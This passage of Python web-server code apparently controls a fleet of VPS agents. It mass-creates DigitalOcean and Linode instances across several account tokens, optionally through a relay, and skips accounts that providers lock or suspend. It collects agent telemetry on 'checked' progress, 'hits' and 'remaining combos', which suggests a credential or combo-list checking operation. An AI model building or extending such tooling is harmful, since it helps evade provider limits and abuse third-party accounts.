                per_tok_req[s["tok_fp"]] = per_tok_req.get(s["tok_fp"], 0) + 1
            per_tok_done = {fp: 0 for fp in per_tok_req}
            email_str = acct_list[0]["email"] if len(acct_list) == 1 else ", ".join(a["email"] or f"acct#{i + 1}" for i, a in enumerate(acct_list))

            if len(do_jobs) >= 16:
                for k in [k for k, v in list(do_jobs.items()) if v.get("status") != "running"][:8]:
                    do_jobs.pop(k, None)
            job_id = f"do_{secrets.token_hex(4)}"
            job_rec: dict = {
                "job_id": job_id,
                "provider": prov,
                "status": "running",
                "relay_vps_id": relay_vid or "direct",
                "auto_replace": bool(body.auto_replace),
                "replace_delay_s": int(body.replace_delay_s),
                "token_count": len(toks),
                "account_email": email_str,
                "droplet_limit": droplet_limit,
                "existing_before": existing_cnt,
                "requested_count": body.count,
                "delay_s": body.delay_s,
                "tok_fp": acct_list[0]["tok_fp"],
                "per_tok_req": per_tok_req,
                "per_tok_done": per_tok_done,
                "droplets": [],
                "logs": [],
                "error": "",
                "created_at": time.time(),
            }
            do_jobs[job_id] = job_rec

        async def _do_log(msg: str) -> None:
            ts_s = time.strftime("%H:%M:%S")
            line = f"[{ts_s}] {msg}"
            logs = job_rec["logs"]
            logs.append(line)
            if len(logs) > 120:
                del logs[:-120]
            await hub.broadcast_ui({"type": "do_log", "job_id": job_id, "line": line}, owner_user=resolved_user, include_owner=True)

        rep_tag = f" | Auto-replace: +{body.replace_delay_s}s" if body.auto_replace else ""
        await _do_log(f"[{prov_label}] Account(s) [{len(toks)}]: {existing_cnt}/{droplet_limit or '?'} instances | Relay: {relay_vid or 'direct (Induk IP)'}{rep_tag}")

        _, induk_pub = _load_or_create_do_ssh_key()
        all_pubs = [induk_pub] + [k for k in _load_extra_do_pubkeys() if k != induk_pub]
        induk_key_sig = induk_pub.strip().split()[:2]
        acct_key_ids: dict[str, list[object]] = {}
        for a in acct_list:
            fp = a["tok_fp"]
            if fp not in per_tok_req:
                continue
            k_ids: list[object] = []
            if prov == "digitalocean":
                st_k, d_k = await _do_api_call(a["token"], "GET", "/account/keys?per_page=200", relay_vid=relay_vid, provider=prov)
                if 200 <= st_k < 300:
                    for item in (d_k or {}).get("ssh_keys") or []:
                        if isinstance(item, dict) and str(item.get("public_key") or "").strip().split()[:2] == induk_key_sig:
                            if item.get("id") is not None:
                                k_ids = [item["id"]]
                            break
                if not k_ids:
                    st_ak, d_ak = await _do_api_call(a["token"], "POST", "/account/keys", {"name": "ufasproxy-induk", "public_key": induk_pub}, relay_vid=relay_vid, provider=prov)
                    if 200 <= st_ak < 300 and isinstance((d_ak or {}).get("ssh_key"), dict) and d_ak["ssh_key"].get("id") is not None:
                        k_ids = [d_ak["ssh_key"]["id"]]
                await _do_log(f"SSH key ready for {a['email'] or fp[:6]} (DO key_id={k_ids[0] if k_ids else 'cloud-init'}, total_keys={len(all_pubs)})")
            else:
                await _do_log(f"SSH key ready for {a['email'] or fp[:6]} (Linode authorized_keys, total_keys={len(all_pubs)})")
            acct_key_ids[fp] = k_ids

        async def _schedule_auto_replace(d_rec: dict[str, object]) -> None:
            ip_r = str(d_rec.get("ip") or "")
            dn_r = str(d_rec.get("name") or ip_r)
            if not ip_r:
                return
            if body.replace_delay_s > 0:
                d_rec["replace_status"] = f"waiting {body.replace_delay_s}s"
                await _do_log(f"Queued {ip_r} ({dn_r}) for auto-replace in {body.replace_delay_s}s")
                await asyncio.sleep(body.replace_delay_s)
            vid = ""
            async with do_replace_lock:
                nodes, _ = await _list_nodes_live()
                cands = [
                    n for n in nodes
                    if str(n.get("effective_state") or "").upper() == "OFFLINE"
                    and "win" not in str(n.get("os_info") or "").lower()
                    and (prov_jobs.get(str(n.get("vps_id") or "")) or {}).get("status") != "running"
                ]
                cands.sort(key=lambda item: str(item.get("vps_id") or ""))
                if not cands:
                    d_rec["replace_status"] = "no offline vps"
                    await _do_log(f"Auto-replace skipped for {ip_r}: no offline Linux VPS remaining")
                    return
                chosen = cands[0]
                vid = str(chosen["vps_id"])
                prog = (chosen.get("telemetry") or {}).get("progress") or {}
                checked = int(prog.get("checked") or 0)
                total = int(prog.get("total") or 0)
                finished_idle = str(chosen.get("state") or "").upper() == "IDLE" and total > 0 and checked >= total
                auto_resume = not finished_idle
                d_rec["replace_vps"] = vid
                d_rec["replace_status"] = "replacing"
                try:
                    await _launch_ssh_provision(
                        vid,
                        ReplaceVpsBody(
                            host=ip_r,
                            port=22,
                            username="root",
                            induk_url=base_induk_url,
                            use_induk_ssh_key=True,
                            auto_resume=auto_resume,
                        ),
                        request,
                        replace_state=True,
                        auto_resume=auto_resume,
                    )
                except Exception as exc:
                    d_rec["replace_status"] = "error"
                    await _do_log(f"Auto-replace start failed {vid} -> {ip_r}: {exc}")
                    return
                await _do_log(f"Auto-replacing {vid} -> {ip_r} (auto_resume={auto_resume})...")

            deadline_r = time.monotonic() + 420.0
            final_st = "error"
            while time.monotonic() < deadline_r:
                await asyncio.sleep(2.0)
                cur_st = str((prov_jobs.get(vid) or {}).get("status") or "")
                if cur_st in ("ok", "error"):
                    final_st = cur_st
                    break
            d_rec["replace_status"] = final_st
            await _do_log(f"Auto-replace {final_st.upper()}: {vid} -> {ip_r}")

        async def _run_do_job() -> None:
            create_err = ""
            droplet_toks: list[str] = []
            dead_fps: set[str] = set()
            replace_tasks: list[asyncio.Task[None]] = []
            try:
                auth_keys_yaml = "\n".join(f"  - {pk}" for pk in all_pubs)
                user_data = (
                    "#cloud-config\n"
                    "ssh_pwauth: false\n"
                    "ssh_authorized_keys:\n"
                    f"{auth_keys_yaml}\n"
                )
                for i, slot in enumerate(slots, 1):
                    if slot["tok_fp"] in dead_fps:
                        continue
                    d_name = f"{prefix}-{i}".strip("-")
                    if prov == "linode":
                        d_name = re.sub(r"-{2,}", "-", d_name).strip("-")[:63]
                    if d_name in slot["existing_names"]:
                        d_name = f"{prefix}-{i}-{secrets.token_hex(2)}"[:63].strip("-")
                        if prov == "linode":
                            d_name = re.sub(r"-{2,}", "-", d_name).strip("-")[:63]
                    slot["existing_names"].add(d_name)
                    acct_tag = f" [{slot['email'] or slot['tok_fp'][:6]}]" if len(toks) > 1 else ""
                    await _do_log(f"Creating ({i}/{body.count}) {d_name} ({size} @ {region}){acct_tag}...")
                    if prov == "linode":
                        create_ep = "/linode/instances"
                        create_payload: dict[str, object] = {
                            "region": region,
                            "type": size,
                            "image": image,
                            "label": d_name,
                            "root_pass": f"{secrets.token_urlsafe(21)}Aa1!",
                            "authorized_keys": all_pubs,
                            "booted": True,
                        }
                    else:
                        create_ep = "/droplets"
                        create_payload = {
                            "name": d_name,
                            "region": region,
                            "size": size,
                            "image": image,
                            "ipv6": True,
                            "backups": False,
                            "user_data": user_data,
                        }
                        k_ids = acct_key_ids.get(slot["tok_fp"]) or []
                        if k_ids:
                            create_payload["ssh_keys"] = k_ids
                    st_c, d_c = await _do_api_call(
                        slot["token"],
                        "POST",
                        create_ep,
                        create_payload,
                        relay_vid=relay_vid,
                        provider=prov,
                    )
                    dr, st_init, ip_init, ready_init = _cloud_instance_info(prov, d_c)
                    if not (200 <= st_c < 300) or not dr:
                        msg = _cloud_err_msg(d_c, st_c)
                        err_line = f"Create {d_name} failed: {msg}"
                        await _do_log(f"ERROR: {err_line}")
                        is_acct_dead = st_c in (401, 403, 422) or any(w in msg.lower() for w in ("lock", "suspend", "restrict"))
                        if len(toks) > 1 and is_acct_dead:
                            dead_fps.add(slot["tok_fp"])
                            if any(s["tok_fp"] not in dead_fps for s in slots[i:]):
                                await _do_log(f"Skipped inactive account{acct_tag}; continuing with remaining keys.")
                                continue
                        create_err = err_line
                        break
                    job_rec["per_tok_done"][slot["tok_fp"]] = int(job_rec["per_tok_done"].get(slot["tok_fp"]) or 0) + 1
                    await _do_log(f"Created {d_name} (id={dr.get('id')}, status={st_init or 'new'}){acct_tag}")
                    droplet_toks.append(slot["token"])
                    d_rec: dict[str, object] = {
                        "id": dr.get("id"),
                        "name": d_name,
                        "provider": prov,
                        "region": region,
                        "size": size,
                        "image": image,
                        "user": "root",
                        "auth": "ssh_key",
                        "ip": ip_init,
                        "status": st_init or ("provisioning" if prov == "linode" else "new"),
                        "ready": ready_init,
                        "replace_vps": "",
                        "replace_status": "",
                    }
                    if len(toks) > 1:
                        d_rec["account"] = slot["email"] or slot["tok_fp"][:6]
                    job_rec["droplets"].append(d_rec)

                    t_poll0 = time.monotonic()
                    if d_rec["ready"]:
                        await _do_log(f"Ready {d_name}: {d_rec['ip']}")
                    else:
                        poll_ep = f"/linode/instances/{d_rec['id']}" if prov == "linode" else f"/droplets/{d_rec['id']}"
                        poll_deadline = t_poll0 + 90.0
                        while time.monotonic() < poll_deadline:
                            st_g, d_g = await _do_api_call(slot["token"], "GET", poll_ep, relay_vid=relay_vid, provider=prov)
                            if 200 <= st_g < 300:
                                _, st_cur, ip_cur, ready_cur = _cloud_instance_info(prov, d_g)
                                if st_cur:
                                    d_rec["status"] = st_cur
                                if ip_cur:
                                    d_rec["ip"] = ip_cur
                                if ready_cur:
                                    d_rec["ready"] = True
                                    await _do_log(f"Ready {d_name}: {d_rec['ip']}")
                                    break
                            await asyncio.sleep(2.5)
                    poll_elapsed = time.monotonic() - t_poll0

                    if body.auto_replace and d_rec["ready"] and d_rec["ip"]:
                        rt = asyncio.create_task(_schedule_auto_replace(d_rec))
                        replace_tasks.append(rt)

                    if i < len(slots) and body.delay_s > 0:
                        wait_s = round(random.uniform(body.delay_s * 0.85, body.delay_s * 1.15), 1) if body.delay_s >= 5 else float(body.delay_s)
                        if body.delay_s >= 30:
                            wait_s = max(0.0, round(wait_s - poll_elapsed, 1))
                        if wait_s > 0:
                            await _do_log(f"Waiting {wait_s:.0f}s before creating droplet {i + 1}/{len(slots)}...")
                            await asyncio.sleep(wait_s)

                if job_rec["droplets"] and any(not r.get("ready") for r in job_rec["droplets"]):
                    await _do_log("Waiting for remaining instances to finish booting...")
                    deadline = time.monotonic() + 120.0
                    while time.monotonic() < deadline:
                        pend_pairs = [
                            (r, t) for r, t in zip(job_rec["droplets"], droplet_toks)
                            if not r.get("ready")
                        ]
                        if not pend_pairs:
                            break
                        res_list = await asyncio.gather(
                            *(
                                _do_api_call(
                                    d_tok,
                                    "GET",
                                    f"/linode/instances/{r['id']}" if prov == "linode" else f"/droplets/{r['id']}",
                                    relay_vid=relay_vid,
                                    provider=prov,
                                )
                                for r, d_tok in pend_pairs
                            ),
                            return_exceptions=True,
                        )
                        for (rec, _), res_i in zip(pend_pairs, res_list):
                            if isinstance(res_i, Exception):
                                continue
                            st_g, d_g = res_i
                            if 200 <= st_g < 300:
                                _, st_cur, ip_cur, ready_cur = _cloud_instance_info(prov, d_g)
                                prev_ready = bool(rec.get("ready"))
                                if st_cur:
                                    rec["status"] = st_cur
                                if ip_cur:
                                    rec["ip"] = ip_cur
                                if ready_cur and not prev_ready:
                                    rec["ready"] = True
                                    await _do_log(f"Ready {rec['name']}: {rec['ip']}")
                                    if body.auto_replace:
                                        replace_tasks.append(asyncio.create_task(_schedule_auto_replace(rec)))
                        await asyncio.sleep(2.5)
                if replace_tasks:
                    await _do_log(f"Waiting for {len(replace_tasks)} auto-replace task(s) to finish...")
                    await asyncio.gather(*replace_tasks, return_exceptions=True)
                if create_err:
                    job_rec["error"] = create_err[:200]
                    job_rec["status"] = "error"
                    await _do_log(f"FAILED: {job_rec['error']}")
                elif any(not r.get("ready") for r in job_rec["droplets"]):
                    job_rec["error"] = "Timed out waiting for all instances to become active"
                    job_rec["status"] = "error"
                    await _do_log(f"FAILED: {job_rec['error']}")
                else:
                    job_rec["status"] = "done"
                    await _do_log(f"Done: {len(job_rec['droplets'])}/{len(job_rec['droplets'])} instances ready (SSH key ready)")
            except asyncio.CancelledError:
                job_rec["status"] = "error"
                job_rec["error"] = "Cancelled"
                raise
            except Exception as exc:
                job_rec["status"] = "error"
                job_rec["error"] = str(exc)[:200]
                with contextlib.suppress(Exception):
                    await _do_log(f"ERROR: {job_rec['error']}")

        t_do = asyncio.create_task(_run_do_job())
        ssh_tasks.add(t_do)
        t_do.add_done_callback(ssh_tasks.discard)
        return {
            "ok": True,
            "provider": prov,
            "job_id": job_id,
            "relay_vps_id": relay_vid or "direct",
            "token_count": len(toks),
            "account_email": job_rec["account_email"],
            "droplet_limit": droplet_limit,
            "remaining_after": max(0, total_rem - body.count) if total_rem is not None else None,
        }

    _DO_INTERNAL_KEYS = {"tok_fp", "per_tok_req", "per_tok_done"}

    @app.get("/api/v1/do/jobs", dependencies=[Depends(require_owner_auth)])
    async def list_do_jobs():
        jobs_sorted = sorted(do_jobs.values(), key=lambda r: float(r.get("created_at") or 0.0), reverse=True)
        return {"jobs": [{k: v for k, v in r.items() if k not in _DO_INTERNAL_KEYS} for r in jobs_sorted]}

    @app.get("/api/v1/do/jobs/{job_id}", dependencies=[Depends(require_owner_auth)])
    async def get_do_job_status(job_id: str):
        jid = _validate_safe_id(job_id, "job_id")
        rec = do_jobs.get(jid)
        if rec is None:
            raise HTTPException(status_code=404, detail="DO job not found")
        return {k: v for k, v in rec.items() if k not in _DO_INTERNAL_KEYS}

    @app.get("/api/v1/system/backup", dependencies=[Depends(require_owner_auth)])
    async def download_backup():
        bak_path = await export_induk_bundle_to_file(db, base_data)
        return FileResponse(
            bak_path,
            media_type="application/gzip",
            filename="induk-backup.tar.gz",
            background=BackgroundTask(shutil.rmtree, os.path.dirname(bak_path), True),
        )

    @app.post("/api/v1/system/restore", dependencies=[Depends(require_owner_auth)])
    async def upload_restore(bundle: UploadFile = File(...), user: dict = Depends(require_ui_auth)):
        eff_owner = _tenant_of(user)
        max_bytes = 256 * 1024 * 1024
        chunks: list[bytes] = []
        total_rx = 0
        while True:
            part = await bundle.read(1024 * 1024)
            if not part:
                break
            total_rx += len(part)
            if total_rx > max_bytes:
                raise HTTPException(status_code=413, detail="Backup file too large (max 256 MB)")
            chunks.append(part)
        raw = b"".join(chunks)
        try:
            async with _get_bank_lock(eff_owner):
                res = await restore_induk_bundle(raw, base_data, db, owner_user=eff_owner)
                _invalidate_token_cache(None)
                live_nodes.clear()
                bcast_state["last_inputs"] = {}
                collector_tier_cache.clear()
                in_flight_withdraw.clear()
        except ValueError as ve:
            raise HTTPException(status_code=400, detail=str(ve))
        except Exception as exc:
            raise HTTPException(status_code=400, detail=f"Restore failed: {exc}") from exc
        await _broadcast_snapshot()
        await hub.broadcast_ui({"type": "bank_updated"})
        return res

    @app.get("/api/v1/vps/{vps_id}/remaining-combo")
    async def get_vps_remaining_combo(vps_id: str, job_id: str = Query(default=""), user: dict = Depends(require_ui_auth)):
        vid = _validate_safe_id(vps_id, "vps_id")
        matched = await _assert_vps_access(user, [vid])
        node_owner = str(matched[0].get("owner_user") or resolved_user)
        res = await _compute_remaining_combo_for_vps(vid, node_owner, job_id)
        if not res.get("ok"):
            raise HTTPException(status_code=int(res.get("status_code") or 404), detail=str(res.get("detail") or "Failed"))
        res.pop("has_done", None)
        return res

    @app.post("/api/v1/system/migrate-induk", dependencies=[Depends(require_owner_auth)])
    async def migrate_induk(body: MigrateIndukBody):
        new_url = body.new_induk_url.strip().rstrip("/")
        new_gw = body.new_ufasproxy_url.strip().rstrip("/")
        if not new_url and not new_gw:
            raise HTTPException(status_code=400, detail="new_induk_url or new_ufasproxy_url is required")
        for label, val in (("new_induk_url", new_url), ("new_ufasproxy_url", new_gw)):
            if not val:
                continue
            if any(ch.isspace() or ord(ch) < 32 for ch in val) or not val.startswith(("http://", "https://")):
                raise HTTPException(status_code=400, detail=f"{label} must be a valid http:// or https:// URL")
        nodes, _ = await db.list_nodes(offline_after_s=offline_s, stall_after_s=stall_s)
        known = {n["vps_id"] for n in nodes}
        if body.vps_ids:
            targets = list(dict.fromkeys(_validate_safe_id(v, "vps_id") for v in body.vps_ids))
            unknown = [v for v in targets if v not in known]
            if unknown:
                raise HTTPException(status_code=404, detail=f"Unknown VPS IDs: {', '.join(unknown)}")
        else:
            targets = [n["vps_id"] for n in nodes]
        payload = {}
        if new_url:
            payload["new_induk_url"] = new_url
        if new_gw:
            payload["new_ufasproxy_url"] = new_gw
        queued = [await _push_command_to_node(vid, "SET_INDUK", payload) for vid in targets]
        return {"ok": True, "new_induk_url": new_url, "new_ufasproxy_url": new_gw, "queued": queued}

    static_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "static")
    if os.path.isdir(static_dir):
        app.mount("/static", StaticFiles(directory=static_dir), name="static")

        @app.get("/", include_in_schema=False)
        async def serve_index():
            return FileResponse(
                os.path.join(static_dir, "index.html"),
                headers={"Cache-Control": "no-store, no-cache, must-revalidate"},
            )

    @app.websocket("/ws/agent")
    async def ws_agent(ws: WebSocket):
        ip = _ws_client_ip(ws)
        try:
            agent_limiter.check(ip)
        except HTTPException:
            await ws.close(code=4429)
            return
        tok = _bearer_token(ws.headers.get("authorization"))
        vps_id = await _verify_agent_token_cached(tok)
        if not vps_id:
            agent_limiter.record_fail(ip)
            await ws.close(code=4401)
            return
        agent_limiter.reset(ip)
        try:
            await _assert_agent_active(vps_id)
        except HTTPException:
            await ws.close(code=4403)
            return
        if ws_ip_counts.get(ip, 0) >= 30:
            await ws.close(code=4029)
            return
        await ws.accept()
        ws_ip_counts[ip] += 1
        try:
            old_ws = hub.agent_sockets.get(vps_id)
            if old_ws is not None and old_ws is not ws:
                with contextlib.suppress(Exception):
                    await asyncio.wait_for(old_ws.close(code=4000), timeout=1.5)
            hub.agent_sockets[vps_id] = ws
            await db.touch_seen(vps_id, state="ONLINE")

            await _flush_ws_commands(vps_id, ws, only_pending=False)

            await _broadcast_snapshot()

            while not app_closing[0]:
                try:
                    raw_txt = await asyncio.wait_for(ws.receive_text(), timeout=2.0)
                except asyncio.TimeoutError:
                    continue
                if len(raw_txt) > 131072:
                    continue
                try:
                    data = json.loads(raw_txt)
                except Exception:
                    continue
                if not isinstance(data, dict):
                    continue
                mtype = str(data.get("type") or "")
                if mtype == "telemetry":
                    now_t = time.time()
                    ln = live_nodes.setdefault(vps_id, {})
                    prev_st = str(ln.get("state") or "").upper()
                    prev_tel = ln.get("telemetry") if isinstance(ln.get("telemetry"), dict) else {}
                    prev_job = str(prev_tel.get("job_id") or "")
                    prev_prog = prev_tel.get("progress") if isinstance(prev_tel.get("progress"), dict) else {}
                    prev_chk = int(prev_prog.get("checked") or 0)
                    prev_tel_at = float(ln.get("last_telemetry_at") or 0.0)
                    new_st = str(data.get("agent_state") or "ONLINE").upper()
                    new_prog = data.get("progress") if isinstance(data.get("progress"), dict) else {}
                    new_chk = int(new_prog.get("checked") or 0)
                    raw_job = str(data.get("job_id") or "").strip()
                    new_job = raw_job if (not raw_job or (_VPS_ID_PAT.match(raw_job) and ".." not in raw_job)) else ""
                    tel_at = now_t
                    if (
                        prev_tel_at > 0
                        and new_st in ("RUNNING", "ROTATING")
                        and prev_st in ("RUNNING", "ROTATING")
                        and new_job
                        and new_job == prev_job
                        and new_chk > 0
                        and new_chk <= prev_chk
                    ):
                        tel_at = prev_tel_at
                    _tel_keys = (
                        "type", "agent_state", "os_info", "agent_version", "job_id",
                        "progress", "smart", "vpn", "top_hits", "log_tail",
                        "local_inputs", "host", "benchmark",
                    )
                    clean_t = {k: data[k] for k in _tel_keys if k in data}
                    if new_job:
                        clean_t["job_id"] = new_job
                    else:
                        clean_t.pop("job_id", None)
                    if isinstance(clean_t.get("log_tail"), list):
                        clean_t["log_tail"] = [str(x)[:220] for x in clean_t["log_tail"][-50:]]
                    ln.update(
                        {
                            "state": new_st,
                            "last_seen": now_t,
                            "last_tel_recv": now_t,
                            "last_telemetry_at": tel_at,
                            "telemetry": clean_t,
                            "os_info": str(clean_t.get("os_info") or ln.get("os_info") or ""),
                            "dirty_tel": clean_t,
                        }
                    )
                    last_flush = float(ln.get("last_db_flush") or 0.0)
                    has_bench = isinstance(clean_t.get("benchmark"), dict) and bool(clean_t["benchmark"].get("recommended_workers")) and not ln.get("bench_flushed")
                    if last_flush <= 0.0 or (now_t - last_flush) >= 20.0 or new_st != prev_st or new_job != prev_job or has_bench:
                        await db.update_telemetry(vps_id, clean_t)
                        ln["last_db_flush"] = now_t
                        ln["last_db_seen"] = now_t
                        ln["dirty_tel"] = None
                        if has_bench:
                            ln["bench_flushed"] = True
                    _schedule_snapshot_broadcast()
                elif mtype == "cmd_ack":
                    cmd_id = str(data.get("cmd_id") or "")
                    ok = bool(data.get("ok", True))
                    msg = str(data.get("message") or "")
                    await db.ack_command(vps_id, cmd_id, ok=ok, message=msg)
                    cmd_type = await db.get_command_type(vps_id, cmd_id)
                    ack_entry = pending_cmd_acks.pop(cmd_id, None)
                    if ack_entry is not None:
                        ack_entry[1].set()
                    if cmd_type == "RESTORE_OUTPUTS":
                        await _flush_ws_commands(vps_id, ws, only_pending=True)
                    elif cmd_type == "STOP" and ok:
                        with contextlib.suppress(Exception):
                            await _release_broker_leases(vps_id=vps_id)
                    await _touch_seen_throttled(vps_id)
                    ack_owner = await db.get_node_owner(vps_id) or resolved_user
                    await hub.broadcast_ui(
                        {"type": "cmd_ack", "vps_id": vps_id, "cmd_id": cmd_id, "cmd_type": cmd_type, "ok": ok, "message": msg},
                        owner_user=ack_owner,
                        include_owner=True,
                    )
                elif mtype == "ping":
                    await _touch_seen_throttled(vps_id)
                    await ws.send_json({"type": "pong", "ts": time.time()})
        except (WebSocketDisconnect, Exception):
            pass
        finally:
            cur_ws_n = ws_ip_counts.get(ip, 0) - 1
            if cur_ws_n <= 0:
                ws_ip_counts.pop(ip, None)
            else:
                ws_ip_counts[ip] = cur_ws_n
            if hub.agent_sockets.get(vps_id) is ws:
                hub.agent_sockets.pop(vps_id, None)
            ln_fin = live_nodes.get(vps_id)
            if hub.agent_sockets.get(vps_id) is None and ln_fin and ln_fin.get("dirty_tel") is not None:
                with contextlib.suppress(Exception):
                    await db.update_telemetry(vps_id, ln_fin["dirty_tel"])
                    ln_fin["last_db_flush"] = time.time()
                    ln_fin["dirty_tel"] = None
            if hub.agent_sockets.get(vps_id) is None:
                for rid, (exp_vid, fut) in list(pending_file_rpcs.items()):
                    if exp_vid == vps_id and not fut.done():
                        fut.set_exception(RuntimeError("agent disconnected"))
                for cid, (exp_vid, ev) in list(pending_cmd_acks.items()):
                    if exp_vid == vps_id:
                        pending_cmd_acks.pop(cid, None)
                        ev.set()
            if not app_closing[0]:
                with contextlib.suppress(RuntimeError, Exception):
                    await _broadcast_snapshot()

    @app.websocket("/ws/ui")
    async def ws_ui(ws: WebSocket):
        ip = _ws_client_ip(ws)
        try:
            limiter.check(ip)
        except HTTPException:
            await ws.close(code=4429)
            return
        ticket = ws.query_params.get("ticket", "")
        key = ws.headers.get("x-api-key") or ""
        t_rec = ws_tickets.pop(ticket, None) if ticket else None
        ws_user: dict | None = None
        if t_rec and t_rec[0] > time.monotonic() and t_rec[1] == ip:
            cand_u = await db.get_user(t_rec[2])
            if cand_u is not None and str(cand_u.get("status")) == "active":
                exp = float(cand_u.get("expires_at") or 0.0)
                if exp == 0.0 or exp > time.time():
                    ws_user = cand_u
        if ws_user is None and _same_origin_ok(ws.headers, ws.client.host if ws.client else ""):
            ws_user = await _resolve_user_from_token(ws.cookies.get(_UI_SESSION_COOKIE))
        if ws_user is None and resolved_key and key and hmac.compare_digest(key, resolved_key):
            ws_user = await _owner_api_key_user()
        if ws_user is None:
            limiter.record_fail(ip)
            await ws.close(code=4401)
            return
        limiter.reset(ip)
        if ws_ip_counts.get(ip, 0) >= 20:
            await ws.close(code=4029)
            return
        await ws.accept()
        ws_ip_counts[ip] += 1
        try:
            hub.ui_sockets.add(ws)
            hub.ui_socket_meta[ws] = {
                "username": str(ws_user.get("username") or ""),
                "role": str(ws_user.get("role") or "vip"),
            }
            ws_scope = None if str(ws_user.get("role") or "") == "owner" else str(ws_user.get("username") or "")
            await ws.send_json(await _build_snapshot(strip_unchanged_inputs=False, owner_user=ws_scope))
            while not app_closing[0]:
                try:
                    msg = await asyncio.wait_for(ws.receive_text(), timeout=2.0)
                except asyncio.TimeoutError:
                    continue
                if msg == "ping":
                    await ws.send_json({"type": "pong"})
        except (WebSocketDisconnect, Exception):
            pass
        finally:
            cur_ws_n = ws_ip_counts.get(ip, 0) - 1
            if cur_ws_n <= 0:
                ws_ip_counts.pop(ip, None)
            else:
                ws_ip_counts[ip] = cur_ws_n
            hub.ui_sockets.discard(ws)
            hub.ui_socket_meta.pop(ws, None)

    return app


app = create_app()
